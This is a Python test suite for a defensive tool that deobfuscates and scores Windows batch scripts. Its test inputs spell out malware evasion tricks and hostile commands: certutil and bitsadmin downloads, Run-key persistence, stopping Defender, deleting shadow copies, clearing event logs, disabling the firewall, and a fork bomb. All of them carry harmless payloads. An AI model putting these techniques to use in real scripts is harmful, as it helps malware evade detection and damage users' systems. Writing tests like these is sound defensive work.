"""A batch file as the input. Every input is written here and does nothing harmful."""

import base64
import io
import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import time
import unittest
import zipfile

from tests.test_batch import followed
from tests.test_cli import pe_fixture
from unpack_score import score_report
import unpack_source

ROOT = Path(__file__).resolve().parent.parent
HOME = "C:\\Users\\Alex"
DESKTOP = HOME + "\\Desktop"
TEMP = HOME + "\\AppData\\Local\\Temp"
RUN_KEY = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"


def read(text, name="sample.bat", seconds=15):
    data = text if isinstance(text, bytes) else text.replace("\n", "\r\n").encode()
    found = unpack_source.read(data, "batch", name, seconds)
    assert not found.failed and found.ended != "crash", found.notes
    return found


def done(found, may=False):
    return [(item["action"], item["detail"]) for item in found.actions if item["may"] is may]


def every(found):
    return [(item["action"], item["detail"]) for item in found.actions]


def layers(found):
    return {(item["name"], item["format"]): item["data"].decode("utf-8", "replace") for item in found.layers}


def score(found, name="sample.bat"):
    return score_report({**found.report("batch"), "input": {"name": name}})["value"]


def caret(word):
    return "^".join(word)


class Disguises(unittest.TestCase):
    def test_carets_and_quotes_in_words(self):
        found = read(f'@echo off\n{caret("echo")} one> a.txt\n{caret("curl")} -o b.txt http://exa^mple.org/b\n'
                     'w""hoami\n')
        self.assertIn(("write", DESKTOP + "\\a.txt"), done(found))
        self.assertIn(("download", f"http://example.org/b to {DESKTOP}\\b.txt"), done(found))
        self.assertIn(("checks", "whoami"), done(found))
        self.assertIn("echo one> a.txt", found.readable[1].decode())

    def test_substrings_of_one_alphabet(self):
        alphabet = "abcdefghijklmnopqrstuvwxyz"
        spelled = "".join(f"%z:~{alphabet.index(letter)},1%" for letter in "start")
        found = read(f"@echo off\nset z={alphabet}\n{spelled} http://example.org/page\n")
        self.assertEqual(done(found), [("navigate", "http://example.org/page")])
        readable = found.readable[1].decode()
        self.assertIn("start http://example.org/page", readable)
        self.assertNotIn(alphabet, readable)

    def test_delayed_substrings_in_a_loop_over_numbers(self):
        found = read('@echo off\nsetlocal enabledelayedexpansion\nset "key=gnip .elpmaxe gro"\nset "out="\n'
                     'for /l %%i in (3,-1,0) do set "out=!out!!key:~%%i,1!"\n!out! example.org\n')
        self.assertIn(("run", "ping example.org"), done(found))
        self.assertIn(("connect", "example.org"), done(found))

    def test_one_variable_for_each_letter(self):
        letters = "del nots.x"
        sets = "".join(f'set "v{index}={letter}"\n' for index, letter in enumerate(letters))
        line = "".join(f"%v{letters.index(letter)}%" for letter in "del notes.txt".replace("e", "e"))
        found = read("@echo off\n" + sets + line + "\n")
        self.assertIn(("delete", DESKTOP + "\\notes.txt"), done(found))
        self.assertNotIn("set", found.readable[1].decode())

    def test_thousands_of_lines_that_only_set_junk(self):
        junk = "".join(f"set junk{index}=qzv{index}\n" for index in range(6000))
        found = read("@echo off\n" + junk + "set a=who\nset b=ami\n%a%%b%\n" + junk.replace("junk", "more")
                     + "%a%%b% /groups\n%a%%b% /priv\n%a%%b% /user\n")
        self.assertIn(("run", "whoami /priv"), done(found))
        self.assertIn(("run", "whoami /user"), done(found))
        self.assertNotIn("junk12", found.readable[1].decode())

    def test_names_that_nothing_sets_and_so_hold_nothing(self):
        found = read("@echo off\nec%qhzkd%ho hidden> a%kkw%.txt\nta%plmq%skk%vbn%ill /f /im calc.exe\n")
        self.assertIn(("write", DESKTOP + "\\a.txt"), done(found))
        self.assertIn(("end-process", "calc.exe"), done(found))

    def test_environment_variables_as_stores_of_letters(self):
        # %comspec% is C:\Windows\System32\cmd.exe and %public% is C:\Users\Public.
        found = read("@echo off\n%comspec:~-7,3% /c %public:~3,1%%comspec:~-6,1%o hi\n"
                     "%comspec% /c ren a.txt b.txt\n")
        self.assertIn(("run", "cmd /c Umo hi"), done(found))
        self.assertIn(("copy", f"{DESKTOP}\\a.txt to {DESKTOP}\\b.txt"), done(found))

    def test_commands_that_a_loop_over_text_builds(self):
        found = read('@echo off\nfor /f "tokens=1,2" %%a in ("lruc exe.clac") do set "first=%%a" & set "second=%%b"\n'
                     'for /f "delims=" %%c in (\'echo schtasks /create /tn Note /tr calc.exe /sc daily\') do %%c\n')
        self.assertIn(("persist", "schtasks /create /tn Note /tr calc.exe /sc daily"), done(found))

    def test_call_reads_the_variables_twice(self):
        found = read("@echo off\nset a=sys\nset b=teminfo\nset c=%%a%%%%b%%\ncall %c%\ncall set d=%c%\n%d% /s host\n")
        self.assertIn(("checks", "systeminfo"), done(found))
        self.assertIn(("checks", "systeminfo /s host"), done(found))

    def test_labels_in_a_random_order(self):
        found = read("@echo off\ngoto q7\n:x1\necho three>>log.txt\nexit /b\n:q7\necho one>log.txt\ngoto m2\n:zz\nnetstat -an\n"
                     "exit /b\n:m2\necho two>>log.txt\ngoto x1\n")
        written = [item for item in found.layers if item["name"] == "log.txt"]
        self.assertEqual(written, [])
        self.assertIn(("write", DESKTOP + "\\log.txt"), done(found))
        self.assertIn(("checks", "netstat -an"), done(found, may=True))

    def test_a_utf16_mark_that_makes_editors_show_nonsense(self):
        found = read(b"\xff\xfe\r\n@cls\r\n@echo off\r\nipconfig /all\r\n")
        self.assertIn(("checks", "ipconfig /all"), done(found))
        self.assertTrue(any("editors" in note for note in found.notes))

    def test_a_code_page(self):
        found = read("@echo off\nchcp 65001 >nul\necho Grüße> gruß.txt\n")
        self.assertIn(("write", DESKTOP + "\\gruß.txt"), done(found))

    def test_everything_on_one_line(self):
        found = read("@echo off&set a=net&set b=stat&call %%a%%%%b%% -an&echo done>n.txt&del n.txt")
        self.assertIn(("checks", "netstat -an"), done(found))
        self.assertIn(("delete", DESKTOP + "\\n.txt"), done(found))

    def test_goto_over_a_block_of_data(self):
        found = read("@echo off\ngoto main\nQWxsIHRoaXMgaXMgZGF0YSBhbmQgbm8gY29tbWFuZCBhdCBhbGw\n<<<junk>>>\n:main\nwhoami\n")
        self.assertEqual(every(found), [("run", "whoami"), ("checks", "whoami")])


class Blocks(unittest.TestCase):
    PAYLOAD = "@echo off\necho from the block\nwhoami\n"

    def test_certutil_decodes_a_block_of_the_file(self):
        found = read("@echo off\ncertutil -f -decode \"%~f0\" \"%temp%\\second.bat\" >nul\ncall \"%temp%\\second.bat\"\nexit /b\n"
                     "-----BEGIN CERTIFICATE-----\n" + base64.b64encode(self.PAYLOAD.encode()).decode() +
                     "\n-----END CERTIFICATE-----\n")
        self.assertEqual(layers(found)["second.bat", "batch"], self.PAYLOAD)
        self.assertIn(("write", TEMP + "\\second.bat"), done(found))

    def test_findstr_cuts_a_part_out_of_the_file(self):
        found = read('@echo off\nfindstr /b /c:"::V " "%~f0" > "%temp%\\a.vbs"\ncscript //nologo "%temp%\\a.vbs"\nexit /b\n'
                     '::V WScript.Echo "hello"\n')
        self.assertIn('WScript.Echo "hello"', layers(found)["a.vbs", "vbscript"])

    def test_more_cuts_the_end_of_the_file(self):
        found = read('@echo off\nmore +3 "%~f0" > "%temp%\\a.ps1"\nexit /b\nWrite-Host "cut out"\n')
        self.assertEqual(layers(found)["a.ps1", "powershell"].split(), ["Write-Host", '"cut', 'out"'])

    def test_an_archive_behind_the_end(self):
        archive = io.BytesIO()
        with zipfile.ZipFile(archive, "w") as made:
            made.writestr("inside.txt", "text")
        head = b'@echo off\r\ntar -xf "%~f0" -C "%temp%"\r\nexit /b\r\n'
        found = read(head + archive.getvalue())
        self.assertEqual([item["name"] for item in found.layers], ["appended.bin"])
        self.assertEqual(found.layers[0]["data"], archive.getvalue())
        self.assertEqual([action for action, _ in every(found)], ["run"])

    def test_base64_in_comment_lines(self):
        code = 'Write-Host "from the comments"; $a = 1; Start-Sleep 1'
        coded = base64.b64encode(code.encode()).decode()
        found = read("@echo off\npowershell -nop -c \"$t=(gc '%~f0') -match '^::' -replace '^::';"
                     "iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($t -join '')))\"\nexit /b\n"
                     f"::{coded[:40]}\n::{coded[40:]}\n")
        self.assertEqual(layers(found)["block.ps1", "powershell"], code)


class TwoLanguages(unittest.TestCase):
    def test_batch_and_powershell(self):
        text = '<# : batch\n@echo off\npowershell -nop "iex (${%~f0} | out-string)"\ngoto :eof\n#>\nWrite-Host "both"\n'
        found = read(text)
        self.assertIn('Write-Host "both"', layers(found)["script.ps1", "powershell"])
        self.assertEqual([action for action, _ in every(found)], ["run"])
        self.assertTrue(any("PowerShell at the same time" in note for note in found.notes))

    def test_batch_and_jscript(self):
        found = read('@if (@X)==(@Y) @end /*\n@echo off\ncscript //nologo //e:jscript "%~f0"\nexit /b\n*/\n'
                     'WScript.Echo("from jscript");\n')
        code = layers(found)["script.js", "javascript"]
        self.assertIn('WScript.Echo("from jscript");', code)
        self.assertNotIn("@if", code)
        self.assertEqual([action for action, _ in every(found)], ["run"])

    def test_batch_and_a_windows_script_file(self):
        found = read('<!-- : begin\n@echo off\ncscript //nologo "%~f0?.wsf"\nexit /b\n-->\n<job><script language="VBScript">'
                     'WScript.Echo "wsf"</script></job>\n')
        self.assertIn('WScript.Echo "wsf"', layers(found)["script.wsf", "vbscript"])

    def test_code_on_the_line_of_mshta(self):
        found = read('@echo off\nmshta vbscript:Execute("msgbox 1:close")\n')
        self.assertIn('Execute("msgbox 1:close")', layers(found)["inline.vbs", "vbscript"])

    def test_a_vbscript_written_line_by_line(self):
        found = read('@echo off\necho Set s = CreateObject("WScript.Shell")> "%temp%\\r.vbs"\n'
                     'echo s.Run "calc.exe", 0 >> "%temp%\\r.vbs"\nwscript "%temp%\\r.vbs"\ndel "%temp%\\r.vbs"\n')
        code = layers(found)["r.vbs", "vbscript"]
        self.assertEqual(code.splitlines(), ['Set s = CreateObject("WScript.Shell")', 's.Run "calc.exe", 0 '])
        self.assertEqual([action for action, _ in every(found)], ["write", "run", "delete"])

    def test_a_script_written_from_a_group(self):
        found = read('@echo off\n(\necho $u = "http://example.org/a"\necho Write-Host $u\n) > "%temp%\\a.ps1"\n'
                     'powershell -ep bypass -file "%temp%\\a.ps1"\n')
        self.assertEqual(layers(found)["a.ps1", "powershell"].splitlines(), ['$u = "http://example.org/a"', "Write-Host $u"])

    def test_powershell_with_an_encoded_command(self):
        code = "Write-Host 'encoded'"
        coded = base64.b64encode(code.encode("utf-16le")).decode()
        found = read(f"@echo off\npowershell.exe -NoP -W Hidden -enc {coded}\n")
        self.assertEqual(layers(found)["command.ps1", "powershell"], code)
        self.assertGreaterEqual(score(found), 15)

    def test_commands_through_a_pipe_and_another_cmd(self):
        found = read('@echo off\necho whoami /all | cmd\ncmd /v:on /c "set x=calc& start !x!.exe"\n')
        self.assertIn(("checks", "whoami /all"), done(found))
        self.assertIn(("run", "calc.exe"), done(found))


class Steps(unittest.TestCase):
    def test_downloads_of_the_tools_of_windows(self):
        found = read("@echo off\nbitsadmin /transfer job /download /priority high http://example.org/a.exe %TEMP%\\a.exe\n"
                     "certutil -urlcache -split -f http://example.org/b.exe b.exe\nstart b.exe\n")
        self.assertIn(("download", f"http://example.org/a.exe to {TEMP}\\a.exe"), done(found))
        self.assertIn(("download", f"http://example.org/b.exe to {DESKTOP}\\b.exe"), done(found))
        self.assertIn(("run", "b.exe"), done(found))
        self.assertGreaterEqual(score(found), 40)

    def test_what_changes_windows(self):
        found = read(f'@echo off\nreg add {RUN_KEY} /v Note /d "%APPDATA%\\note.exe" /f\nsc stop WinDefend\n'
                     "vssadmin delete shadows /all /quiet\nwevtutil cl System\nnet user helper Passw0rd /add\n"
                     "taskkill /f /im calc.exe\nattrib +h +s note.txt\nnetsh advfirewall set allprofiles state off\n")
        self.assertIn(("persist", f"{RUN_KEY}\\Note = {HOME}\\AppData\\Roaming\\note.exe"), done(found))
        self.assertIn(("end-process", "service WinDefend"), done(found))
        code = "iwr http://example.org/later -OutFile a.exe"
        stored = read(f'@echo off\nreg add {RUN_KEY} /v Note /d "powershell -enc {base64.b64encode(code.encode("utf-16-le")).decode()}" /f\n')
        self.assertEqual([text.strip() for text in layers(stored).values()], [code])
        self.assertIn(("delete", "the Windows event log System"), done(found))
        self.assertIn(("end-process", "calc.exe"), done(found))
        self.assertIn("It creates a user account.", found.notes)
        self.assertIn("It turns off the Windows firewall.", found.notes)
        self.assertGreaterEqual(score(found), 70)

    def test_it_asks_for_rights_and_starts_again(self):
        found = read('@echo off\nfltmc >nul 2>&1 || (\n powershell -c "Start-Process \'%~f0\' -Verb RunAs"\n exit /b\n)\n'
                     "bcdedit /set {current} recoveryenabled no\n")
        self.assertIn(("checks", "whether it runs as administrator (fltmc)"), done(found))
        self.assertIn("It asks Windows for administrator rights.", found.notes)
        self.assertIn(("run", "bcdedit /set {current} recoveryenabled no"), every(found))
        self.assertEqual([name for name, _ in layers(found)], ["command.ps1"])

    def test_it_deletes_itself(self):
        found = read('@echo off\nping 127.0.0.1 -n 3 >nul\n(goto) 2>nul & del "%~f0"\n')
        self.assertIn(("delete", DESKTOP + "\\sample.bat"), done(found))
        self.assertNotIn("connect", [action for action, _ in every(found)])
        self.assertGreater(score(found), 0)

    def test_copy_con(self):
        found = read("@echo off\ncopy con note.txt\n")
        self.assertIn(("write", DESKTOP + "\\note.txt (with what somebody types)"), done(found))


class Ordinary(unittest.TestCase):
    def test_a_build_script(self):
        found = read('@echo off\nsetlocal\nset "CONFIG=Release"\nif not "%1"=="" set "CONFIG=%1"\n'
                     'if not exist build mkdir build\nrem build every project\n'
                     'for %%f in (*.sln) do msbuild "%%f" /p:Configuration=%CONFIG%\n'
                     'if errorlevel 1 (\n echo The build failed.\n exit /b 1\n)\n"%JAVA_HOME%\\bin\\java" -version\n'
                     "robocopy build dist *.dll /s\necho Done.\n")
        self.assertIsNone(found.readable)
        self.assertEqual(score(found), 0)
        self.assertEqual(found.layers, [])
        self.assertIn(("run", '"\u2039JAVA_HOME\u203a\\bin\\java" -version'), every(found))
        self.assertIn(("copy", f"{DESKTOP}\\build to {DESKTOP}\\dist"), every(found))

    def test_a_menu(self):
        found = read("@echo off\n:menu\ncls\necho 1 clean\necho 2 show\nset /p pick=Number: \nif \"%pick%\"==\"1\" goto clean\n"
                     "if \"%pick%\"==\"2\" goto show\ngoto menu\n:clean\ndel /q *.tmp\ngoto menu\n:show\nipconfig\npause\ngoto menu\n")
        self.assertIn(("delete", DESKTOP + "\\*.tmp"), every(found))
        self.assertIn(("run", "ipconfig"), every(found))
        self.assertEqual(score(found), 0)

    def test_a_menu_that_jumps_to_what_was_typed(self):
        found = read("@echo off\nchoice /c ab\nset /p n=\ngoto item%n%\n:item1\nhostname\nexit /b\n:item2\nver\ntasklist\nexit /b\n")
        self.assertIn(("checks", "hostname"), done(found, may=True))
        self.assertIn(("checks", "tasklist"), done(found, may=True))

    def test_what_the_user_gives_stays_unknown(self):
        found = read('@echo off\nif "%~1"=="" (echo usage& exit /b)\ncurl -o out.bin %1\ndel %2\n')
        self.assertIn("\u2039argument 1\u203a", " ".join(detail for _, detail in every(found)))


class Limits(unittest.TestCase):
    def check(self, text):
        start = time.monotonic()
        found = read(text, seconds=10)
        self.assertLess(time.monotonic() - start, 13)
        self.assertTrue(any("very often" in note or "too long" in note for note in found.notes), found.notes)
        return found

    def test_an_endless_loop(self):
        found = self.check("@echo off\n:again\nstart calc.exe\ngoto again\n")
        self.assertIn(("run", "calc.exe"), done(found))

    def test_a_huge_range(self):
        self.check("@echo off\nfor /l %%i in (1,1,2000000000) do echo %%i>>n.txt\n")

    def test_a_copy_of_itself_without_end(self):
        found = read("%0|%0\n")
        self.assertIn("It starts itself again.", found.notes)

    def test_shift_until_no_argument_is_left(self):
        found = read('@echo off\n:next\nif "%1"=="-v" (set loud=1) & shift & goto next\n'
                     'if not "%1"=="" echo no option %1\nping example.org\n')
        self.assertIn(("connect", "example.org"), every(found))

    def test_data_that_is_not_text_behind_the_last_command(self):
        tail = b":abc\r\n" + bytes(range(1, 32)) * 4 + b"\r\nstart x.exe > y.txt\r\n"
        found = read(b"@echo off\r\ncurl -o a.txt https://example.org/a.txt\r\nexit /b\r\n" + tail * 20)
        self.assertEqual([action for action, _ in every(found)], ["run", "download"])
        self.assertIn(("appended.bin", None), layers(found))

    def test_the_folder_only_old_programs_see(self):
        found = read('@echo off\nif exist "%windir%\\sysnative\\cmd.exe" (set "c=%windir%\\sysnative\\cmd.exe") '
                     'else (set "c=%windir%\\system32\\cmd.exe")\n"%c%" /c ping example.org\n')
        self.assertIn(("connect", "example.org"), done(found))

    def test_bytes_that_are_no_script(self):
        read(bytes(range(256)) * 50)
        read(b"")


class FieldTechniques(unittest.TestCase):
    """Ways of hiding and of going on, each with harmless commands."""

    def test_each_side_of_a_pipe_reads_the_variables_once_more(self):
        found = read('@echo off\nset "code=ping example.org ^& ping example.net"\necho %%code%% | cmd\n')
        self.assertIn(("connect", "example.net"), done(found))

    def test_code_that_powershell_takes_from_a_variable(self):
        found = read('@echo off\nset "w=Invoke-WebRequest https://example.org/a-file-with-a-long-name -OutFile a"\n'
                     'powershell -c "iex $env:w"\n')
        self.assertIn(("variable.ps1", "powershell"), layers(found))

    def test_an_encoded_text_in_a_variable(self):
        value = base64.b64encode(b"https://example.org/a/long/path/to/a/file.txt").decode()
        found = read(f'@echo off\nset "B={value}"\npowershell -c "[Convert]::FromBase64String($env:B)"\n')
        self.assertIn("example.org/a/long", layers(found)["variable.txt", None])

    def test_a_program_without_a_name_that_is_given_encoded_text(self):
        value = base64.b64encode("Write-Output hello-there".encode("utf-16le")).decode()
        found = read(f'@echo off\n"%nobody%" -nop -e {value}\n')
        self.assertEqual(layers(found)["command.ps1", "powershell"], "Write-Output hello-there")

    def test_the_copy_that_it_starts_takes_another_way(self):
        found = read('@echo off\nif defined again goto two\nver|find "10.0.">nul\nif errorlevel 1 goto two\nset again=1\n'
                     'start "" /min cmd /c "%~f0"\nexit\n:two\nping example.org\n')
        self.assertIn(("connect", "example.org"), done(found))

    def test_an_argument_that_only_the_script_passes(self):
        found = read('@echo off\nif "%~1"=="k9a31f7c2" goto two\ncurl -o a.txt https://example.org/a\nexit /b\n:two\nping example.org\n')
        self.assertIn(("download", f"https://example.org/a to {DESKTOP}\\a.txt"), done(found))
        self.assertIn(("connect", "example.org"), done(found))

    def test_the_way_with_administrator_rights(self):
        for check in ('net session >nul 2>&1\nif %errorlevel% neq 0 (\n powershell -c "Start-Process \'%~f0\' -Verb RunAs"\n exit /b\n)\n',
                      "fltmc >nul 2>&1 || (echo no rights & exit /b 1)\n"):
            with self.subTest(check=check):
                found = read("@echo off\n" + check + "ping example.org\n")
                self.assertIn(("connect", "example.org"), done(found))
                self.assertTrue(any("administrator rights" in note and "may" in note for note in found.notes), found.notes)

    def test_a_first_start_finds_nothing_that_the_script_fetches(self):
        found = read("@echo off\nif exist a.exe goto run\ncurl -o a.exe https://example.org/a\n:run\na.exe\n")
        self.assertIn(("download", f"https://example.org/a to {DESKTOP}\\a.exe"), done(found))

    def test_noise_from_names_that_no_computer_has(self):
        found = read('\u00ff\u00fe&@cls\n@set "\u00e4=abcdefghijklmnopqrstuvwxyz"\n'
                     '%\u00e4:~15,1%%\u00f6\u2605%i%\u00fc%n%\u00e4:~6,1% example.org\n')
        self.assertIn(("connect", "example.org"), done(found))
        self.assertTrue(any("Two bytes" in note for note in found.notes), found.notes)

    def test_a_block_with_a_mark_in_front_of_each_line(self):
        value = base64.b64encode(("Write-Output hello-there; Get-Date; " * 4).encode("utf-8-sig")).decode()
        block = "".join(f"MYMARK{value[at:at + 40]}\n" for at in range(0, len(value), 40))
        found = read('@echo off\nfindstr /b "MYMARK" "%~f0" > x.txt\nexit /b\n' + block)
        self.assertTrue(layers(found)["block.ps1", "powershell"].startswith("Write-Output hello-there"))
        self.assertEqual([action for action, _ in every(found)], ["write"])

    def test_certutil_reads_the_block_between_indented_armor_lines_of_its_own_file(self):
        value = base64.b64encode(b"echo hello from the block\r\n" * 3).decode()
        found = read('@echo off\ncertutil -f -decode "%~f0" out.cmd\nexit /b\n'
                     f'   -----BEGIN X509 CRL-----\n{value}\n-----END X509 CRL-----\n')
        self.assertIn(b"hello from the block", b"".join(item["data"] for item in found.layers))

    def test_a_loader_starts_a_file_with_the_mark_of_utf16(self):
        script = b"\xff\xfe\r\n@echo off\r\na.exe\r\n"
        launches = followed("go.cmd", {"go.cmd": script, "a.exe": bytes(pe_fixture())})[0]
        self.assertTrue(any(command.endswith('a.exe"') and not doubtful for _, command, doubtful in launches), launches)


class Output(unittest.TestCase):
    """The way through unpack.py."""

    def test_the_report(self):
        coded = base64.b64encode("Write-Host 'inner'".encode("utf-16le")).decode()
        script = (f"@echo off\r\nset a=power\r\nset b=shell\r\n%a%%b% -enc {coded}\r\n"
                  "echo Set s = 1> \"%temp%\\x.vbs\"\r\n")
        environment = {**os.environ, "PEELBACK_UNSAFE_HOST_CLI": "1"}
        with tempfile.TemporaryDirectory() as folder:
            path, out = Path(folder, "tool.cmd"), Path(folder, "out")
            path.write_bytes(script.encode())
            subprocess.run([sys.executable, "-B", str(ROOT / "unpack.py"), str(path), "-o", str(out), "--unpack-only", "--recursive"],
                           check=True, capture_output=True, env=environment, timeout=120)
            check = subprocess.run([sys.executable, "-B", str(ROOT / "unpack.py"), "--verify", str(out)], capture_output=True,
                                   env=environment)
            self.assertEqual(check.returncode, 0, check.stderr)
            report = json.loads((out / "report.json").read_text(encoding="utf-8"))
        self.assertEqual(report["about"]["kind"], "batch file")
        self.assertIn("command.ps1", [layer["name"] for layer in report["layers"]])
        self.assertIn("x.vbs", [layer["name"] for layer in report["layers"]])
        self.assertIn("score", report)


if __name__ == "__main__":
    unittest.main()
